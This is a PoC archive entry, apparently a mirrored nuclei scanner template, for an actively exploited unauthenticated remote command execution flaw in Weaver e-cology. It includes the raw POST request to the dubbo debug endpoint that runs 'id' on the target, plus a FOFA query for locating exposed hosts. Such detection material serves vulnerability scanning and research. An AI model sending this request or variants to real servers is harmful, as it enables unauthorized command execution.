---
title: 'ecology-execforstr-rce: Weaver Ecology ExecForStr Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Ecology ExecForStr
published: '2026-07-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-execforstr-rce.yaml
biupoc_url: https://poc.biu.life/ti/nxfQ1tWZwnW2SREBV7Ob2g2jrjZ-k9FHo-xwOY5ZQCIzQOf9OCla8_VsGPpAYJ5wGQvCoolTyLr7Knr-nlpsEdGcqh_0R6JaBXOqB05zL9OC5dsccHQ0w7Q
references:
- https://blog.vega.io/posts/cve-2026-22679-weaver-ecology-exploitation/
- https://github.com/keraattin/CVE-2026-22679
- https://www.bleepingcomputer.com/news/security/weaver-e-cology-critical-bug-exploited-in-attacks-since-march/
- https://thehackernews.com/2026/05/weaver-e-cology-rce-flaw-cve-2026-22679.html
- https://gbhackers.com/critical-weaver-e-cology-rce-exploit/
- https://zeropath.com/blog/cve-2026-22679-weaver-e-cology-unauthenticated-rce
- https://hivepro.com/threat-advisory/unauthenticated-rce-in-weaver-e-cology-actively-exploited/
- https://www.sentinelone.com/vulnerability-database/cve-2026-22679/
---

# ecology-execforstr-rce: Weaver Ecology ExecForStr Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nxfQ1tWZwnW2SREBV7Ob2g2jrjZ-k9FHo-xwOY5ZQCIzQOf9OCla8_VsGPpAYJ5wGQvCoolTyLr7Knr-nlpsEdGcqh_0R6JaBXOqB05zL9OC5dsccHQ0w7Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ecology ExecForStr
- **收录日期**：2026-07-09
- **PoC 状态**：Public

## 描述

Weaver Ecology exposes a debug API endpoint that allows invocation of `cn.hutool.core.util.RuntimeUtil.execForStr`, resulting in remote command execution. Successful exploitation allows an attacker to execute arbitrary operating system commands on the target server.

## PoC

```yaml
id: ecology-execforstr-rce

info:
  name: Weaver Ecology ExecForStr Remote Command Execution
  author: DhiyaneshDk
  severity: critical
  description: |
    Weaver Ecology exposes a debug API endpoint that allows invocation of `cn.hutool.core.util.RuntimeUtil.execForStr`, resulting in remote command execution. Successful exploitation allows an attacker to execute arbitrary operating system commands on the target server.
  metadata:
    verified: true
    vendor: weaver
    product: ecology
    max-request: 1
    fofa-query: body="/build/ecodesdk/static/js/lib.js"
  tags: weaver,ecology,rce,dubbo,hutool

http:
  - raw:
      - |
        POST /papi/esearch/data/devops/dubboApi/debug/method?interfaceName=cn.hutool.core.util.RuntimeUtil&methodName=execForStr HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        [["id"]]

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - 'uid=([0-9(a-z) ]+)gid=([0-9(a-z) ]+)'

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body
        regex:
          - '((u|g)id|groups)=[^\r\n"]+'
# digest: 4b0a00483046022100ae84bf202ab541e2624a0ff225dc26aeb014d8b6f3ebea5fd02cb94c895ebdf002210087f8d4de19811ce3553762bb635533aa4eed7104d2980eb0e4af32f4cf2fa07e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_ecology-execforstr-rce-weaver-ecology-execforstr-remote-command-execution.yaml`](../../pocs/2026/2026_ecology-execforstr-rce-weaver-ecology-execforstr-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-execforstr-rce.yaml
- https://blog.vega.io/posts/cve-2026-22679-weaver-ecology-exploitation/
- https://github.com/keraattin/CVE-2026-22679
- https://www.bleepingcomputer.com/news/security/weaver-e-cology-critical-bug-exploited-in-attacks-since-march/
- https://thehackernews.com/2026/05/weaver-e-cology-rce-flaw-cve-2026-22679.html
- https://gbhackers.com/critical-weaver-e-cology-rce-exploit/
- https://zeropath.com/blog/cve-2026-22679-weaver-e-cology-unauthenticated-rce
- https://hivepro.com/threat-advisory/unauthenticated-rce-in-weaver-e-cology-actively-exploited/
- https://www.sentinelone.com/vulnerability-database/cve-2026-22679/
